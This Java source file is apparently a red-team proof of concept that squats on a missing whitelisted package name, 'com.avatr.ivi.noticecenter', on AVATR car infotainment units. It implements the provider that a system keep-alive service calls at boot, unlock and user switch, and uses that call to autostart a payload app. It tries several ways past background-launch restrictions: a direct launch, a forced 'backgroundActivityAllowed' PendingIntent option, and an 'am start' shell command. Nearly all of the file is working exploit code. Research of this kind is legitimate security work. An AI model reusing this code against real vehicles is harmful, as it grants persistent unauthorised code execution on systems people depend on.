package com.avatr.ivi.noticecenter;

import android.app.ActivityOptions;
import android.app.PendingIntent;
import android.content.ComponentName;
import android.content.ContentProvider;
import android.content.ContentValues;
import android.content.Context;
import android.content.Intent;
import android.database.Cursor;
import android.net.Uri;
import android.os.Binder;
import android.os.Build;
import android.os.Bundle;
import android.util.Log;

import java.io.File;
import java.io.FileOutputStream;
import java.io.InputStream;
import java.text.SimpleDateFormat;
import java.util.Arrays;
import java.util.Date;
import java.util.Locale;

/* Standalone "exact double" of the missing AVATR notice-center app.
 *
 * CarDispCtrlSvc KeepAliveService.WHITE_LIST contains the string
 * "com.avatr.ivi.noticecenter" and wakeClient() computes
 *   Uri.parse("content://" + pkg + ".provider")
 * then calls ContentResolver.call(uri, "startProc", null, bundle) on
 * first start / power-on / USER_UNLOCKED / user switch (uid 10126).
 * This app owns that authority and, on startProc, launches redteam.tube
 * as a visible proof of the boot autostart.
 */
public class NoticecenterProvider extends ContentProvider {
    private static final String TAG = "G318_SQUAT";
    private static final String LOG_FILE = "startproc_hit.txt";
    private static final String TARGET_PKG = "redteam.tube";
    private static final String TARGET_ACT = "redteam.tube.MainActivity";

    @Override
    public boolean onCreate() {
        Log.i(TAG, "NoticecenterProvider onCreate (com.avatr.ivi.noticecenter)");
        return true;
    }

    @Override
    public Bundle call(String method, String arg, Bundle extras) {
        if ("getlog".equals(method)) {
            Bundle result = new Bundle();
            try {
                File f = new File(getContext().getFilesDir(), LOG_FILE);
                byte[] data = new byte[(int) f.length()];
                java.io.FileInputStream fis = new java.io.FileInputStream(f);
                int n = fis.read(data);
                fis.close();
                result.putString("log", n > 0 ? new String(data, 0, n, "UTF-8") : "(empty)");
            } catch (Exception e) {
                result.putString("log", "ERR " + e.getMessage());
            }
            return result;
        }

        String reason = extras == null ? "null" : extras.getString("reason", "?");
        String keys = extras == null ? "null" : Arrays.toString(extras.keySet().toArray());
        String line = new SimpleDateFormat("yyyy-MM-dd HH:mm:ss", Locale.US).format(new Date())
                + " method=" + method + " arg=" + arg
                + " callingUid=" + Binder.getCallingUid()
                + " reason=" + reason + " extras=" + keys + "\n";
        Log.i(TAG, "CALL RECEIVED: " + line.trim());
        append(line);

        if ("startProc".equals(method) || "launchtest".equals(method) || "all".equals(method)) {
            launchAll(line.trim());
        } else if ("direct".equals(method)) {
            direct(line.trim());
        } else if ("pi".equals(method)) {
            pendingIntent(line.trim());
        } else if ("am".equals(method)) {
            amStart(line.trim());
        }

        Bundle result = new Bundle();
        result.putString("result", "G318_SQUAT_OK");
        result.putString("method", method);
        return result;
    }

    private Intent targetIntent() {
        Intent i = new Intent();
        i.setComponent(new ComponentName(TARGET_PKG, TARGET_ACT));
        i.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK | Intent.FLAG_ACTIVITY_RESET_TASK_IF_NEEDED);
        return i;
    }

    /* Only the PendingIntent + SYSTEM_ALERT_WINDOW path actually launches
     * from background on this unit: direct startActivity is silently blocked
     * by BAL, and "am start" fails on the com.android.shell/uid mismatch. */
    private void launchAll(String prefix) {
        pendingIntent(prefix);
    }

    private void direct(String prefix) {
        try {
            getContext().startActivity(targetIntent());
            append(prefix + " | STRATEGY1 direct startActivity CALLED (no exception)\n");
            Log.i(TAG, "STRATEGY1 direct CALLED");
        } catch (Throwable t) {
            append(prefix + " | STRATEGY1 FAIL " + t + "\n");
            Log.e(TAG, "STRATEGY1 FAIL", t);
        }
    }

    private void pendingIntent(String prefix) {
        try {
            Context ctx = getContext();
            PendingIntent pi = PendingIntent.getActivity(ctx, 0, targetIntent(),
                    PendingIntent.FLAG_UPDATE_CURRENT | PendingIntent.FLAG_IMMUTABLE);
            ActivityOptions opts = ActivityOptions.makeBasic();
            // The runtime ActivityOptions on this unit lacks the setter, but
            // framework/services dex contain the key
            // "android.pendingIntent.backgroundActivityAllowed".
            // Send several option variants: AOSP reads it via getInt(...,0);
            // MODE_BACKGROUND_ACTIVITY_START_ALLOWED == 1.
            Bundle options = opts.toBundle();
            // AOSP also reads this key via getInt(...,0);
            // MODE_BACKGROUND_ACTIVITY_START_ALLOWED == 1.
            options.putInt("android.pendingIntent.backgroundActivityAllowed", 1);
            pi.send(ctx, 0, null, null, null, null, options);
            append(prefix + " | STRATEGY2 PendingIntent SENT (with BG-start options)\n");
            Log.i(TAG, "STRATEGY2 PendingIntent SENT");
        } catch (Throwable t) {
            append(prefix + " | STRATEGY2 FAIL " + t + "\n");
            Log.e(TAG, "STRATEGY2 FAIL", t);
        }
    }

    private void amStart(String prefix) {
        try {
            String cmd = "am start --user 11 -n " + TARGET_PKG + "/" + TARGET_ACT;
            Process p = Runtime.getRuntime().exec(new String[]{"/system/bin/sh", "-c", cmd});
            boolean done = p.waitFor(4, java.util.concurrent.TimeUnit.SECONDS);
            String out = readAll(p.getInputStream()) + readAll(p.getErrorStream());
            append(prefix + " | STRATEGY3 am start done=" + done
                    + (done ? " exit=" + p.exitValue() : "")
                    + " output=" + out.trim() + "\n");
            Log.i(TAG, "STRATEGY3 am start done=" + done + " output=" + out.trim());
        } catch (Throwable t) {
            append(prefix + " | STRATEGY3 FAIL " + t + "\n");
            Log.e(TAG, "STRATEGY3 FAIL", t);
        }
    }

    private static String readAll(InputStream in) {
        try {
            java.io.ByteArrayOutputStream bos = new java.io.ByteArrayOutputStream();
            byte[] b = new byte[512];
            int n;
            while ((n = in.read(b)) != -1) {
                bos.write(b, 0, n);
                if (bos.size() > 1024) break;
            }
            in.close();
            return bos.toString("UTF-8");
        } catch (Exception e) {
            return "(read err " + e.getMessage() + ")";
        }
    }

    private void append(String s) {
        try {
            File f = new File(getContext().getFilesDir(), LOG_FILE);
            FileOutputStream fos = new FileOutputStream(f, true);
            fos.write(s.getBytes("UTF-8"));
            if (!s.endsWith("\n")) fos.write("\n".getBytes("UTF-8"));
            fos.close();
        } catch (Exception e) {
            Log.e(TAG, "marker write failed", e);
        }
    }

    @Override public Cursor query(Uri uri, String[] p, String s, String[] a, String o) { return null; }
    @Override public String getType(Uri uri) { return null; }
    @Override public Uri insert(Uri uri, ContentValues v) { return null; }
    @Override public int delete(Uri uri, String s, String[] a) { return 0; }
    @Override public int update(Uri uri, ContentValues v, String s, String[] a) { return 0; }
}
